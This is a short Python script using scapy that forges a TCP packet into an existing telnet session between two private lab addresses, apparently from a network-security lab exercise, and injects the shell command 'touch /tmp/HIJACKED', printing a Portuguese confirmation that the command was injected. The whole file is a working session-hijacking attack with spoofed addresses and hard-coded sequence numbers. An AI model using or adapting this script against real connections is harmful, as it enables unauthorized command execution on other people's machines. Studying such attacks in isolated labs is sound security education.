#!/usr/bin/env python3
from scapy.all import *

ip   = IP(src="10.9.0.6", dst="10.9.0.5")
tcp  = TCP(sport=58284, dport=23, flags="PA", seq=1503804068, ack=4019226652)
data = "touch /tmp/HIJACKED\r\n"
pkt  = ip/tcp/data
ls(pkt)
send(pkt, verbose=0)
print("Comando injetado na sessao telnet!")
